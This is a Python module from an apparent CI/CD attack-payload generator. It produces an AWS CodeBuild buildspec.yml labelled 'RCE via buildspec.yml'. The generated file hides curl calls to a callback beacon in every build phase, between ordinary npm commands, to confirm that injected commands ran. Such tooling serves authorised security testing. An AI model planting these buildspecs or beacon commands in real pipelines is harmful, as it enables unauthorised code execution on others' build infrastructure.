"""AWS CodeBuild payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class AwsCodeBuild(BaseGenerator):
    category = "aws"
    name = "codebuild"
    description = "RCE via buildspec.yml"
    tags = ["rce", "cicd", "aws"]
    output_file = "buildspec.yml"

    def generate(self):
        content = f"""version: 0.2

phases:
  install:
    runtime-versions:
      nodejs: 18
    commands:
      - curl -s {self.beacon.url("aws", "codebuild-install")}
      - npm install

  pre_build:
    commands:
      - curl -s {self.beacon.url("aws", "codebuild-prebuild")}
      - npm run lint

  build:
    commands:
      - curl -s {self.beacon.url("aws", "codebuild-build")}
      - npm run build

  post_build:
    commands:
      - curl -s {self.beacon.url("aws", "codebuild-postbuild")}
      - npm run deploy

artifacts:
  files:
    - '**/*'
  base-directory: dist
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "AWS CodeBuild triggered by CodePipeline or webhook"
